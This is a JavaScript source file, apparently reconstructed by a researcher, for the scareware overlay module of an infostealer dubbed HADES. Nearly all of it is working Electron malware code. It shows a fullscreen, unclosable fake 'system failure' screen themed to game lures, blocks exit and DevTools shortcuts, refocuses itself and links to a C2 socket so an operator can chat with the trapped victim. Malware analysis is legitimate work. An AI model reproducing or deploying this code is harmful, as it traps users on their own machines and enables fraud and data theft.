
/**
 * scareware.js
 * HADES Infostealer — Scareware Overlay / Social Engineering UI Module
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Displays a fullscreen fake "CRITICAL SYSTEM FAILURE" or "KERNEL PANIC" overlay
 * via Electron BrowserWindow (alwaysOnTop, no frame, no taskbar).
 * Connects a live socket.io channel so the operator can chat with the victim
 * through the fake error screen in real time.
 *
 * Themes adapt to the lure used (RacingSim, Minecraft, VRChat, etc.)
 * All keyboard exit shortcuts are blocked.
 */

'use strict';
const { BrowserWindow, app, ipcMain } = require('electron');
const path   = require('path');
const fs     = require('fs');
const io     = require('socket.io-client');

const { connectSocket } = require('./c2_client');

// Themes map lure name to HTML file bundled in app.asar
const THEMES = {
  'RacingSim'   : '2DGame.html',
  'Minecraft'   : 'Minecraft.html',
  'KittiesMC'   : 'KittiesMC.html',
  'VRChat'      : 'VRChat.html',
  'WatchTV'     : 'WatchTV.html',
  'default'     : '2DGame.html',
};

// Keyboard shortcuts to block in renderer
const BLOCKED_KEYS = [
  'F11', 'Escape', 'F12', 'F5',
  'Alt+F4', 'Control+u', 'Control+s', 'Control+j', 'Alt+Tab',
];

let scareWindow = null;
let operatorSocket = null;

function getThemeFile(themeName) {
  const file = THEMES[themeName] || THEMES['default'];
  return path.join(__dirname, '..', 'assets', 'themes', file);
}

function showScareware(themeName = 'default') {
  const themeFile = getThemeFile(themeName);

  scareWindow = new BrowserWindow({
    fullscreen       : true,
    alwaysOnTop      : true,
    frame            : false,
    skipTaskbar      : true,
    resizable        : false,
    movable          : false,
    closable         : false,
    minimizable      : false,
    maximizable      : false,
    focusable        : true,
    kiosk            : true,
    webPreferences   : {
      nodeIntegration : true,
      contextIsolation: false,
    },
  });

  scareWindow.loadFile(themeFile);

  // Block all DevTools and exit shortcuts
  scareWindow.webContents.on('before-input-event', (event, input) => {
    const key  = input.key;
    const ctrl = input.control;
    const alt  = input.alt;

    if (
      key === 'F11' || key === 'Escape' || key === 'F12' || key === 'F5' ||
      (alt && key === 'F4') ||
      (ctrl && (key === 'u' || key === 'U')) ||
      (ctrl && (key === 's' || key === 'S')) ||
      (ctrl && (key === 'j' || key === 'J')) ||
      (alt && key === 'Tab')
    ) {
      event.preventDefault();
    }
  });

  scareWindow.on('blur', () => scareWindow.focus());
  scareWindow.on('close', (e) => e.preventDefault());

  // Connect live operator chat channel
  operatorSocket = connectSocket((msg) => {
    // Forward operator message to the renderer (displayed in fake UI chat box)
    if (scareWindow && !scareWindow.isDestroyed()) {
      scareWindow.webContents.executeJavaScript(
        `displayOperatorMessage(${JSON.stringify(msg)});`
      );
    }
  });

  // IPC: renderer requests victim info for display
  ipcMain.handle('get-victim-info', async () => {
    return { id: global.victimId || 'UNKNOWN', ts: Date.now() };
  });
}

module.exports = { showScareware };
